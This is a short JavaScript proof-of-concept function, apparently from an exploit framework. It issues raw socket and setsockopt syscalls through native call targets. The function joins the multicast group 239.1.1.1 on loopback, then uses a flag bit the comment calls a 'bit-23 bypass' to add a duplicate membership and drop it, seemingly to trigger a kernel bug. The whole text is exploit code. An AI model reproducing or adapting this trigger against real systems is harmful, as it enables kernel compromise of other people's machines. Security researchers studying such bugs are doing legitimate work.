// Fresh IPv4 group 239.1.1.1 on lo0 via the bit-23 bypass.
function poc_run() {
  const t = native_context.targets;
  const mr = malloc(8);
  write32(mr, 0x010101ef);  // 239.1.1.1
  write32(mr + 4, 0x0100007f); // 127.0.0.1
  return [
    { rax: 0x61, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'sock4' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 12, mr, 8], tag: 'add_normal' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'add_bypass' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'add_dup' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000d, mr, 8], tag: 'drop_bypass' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
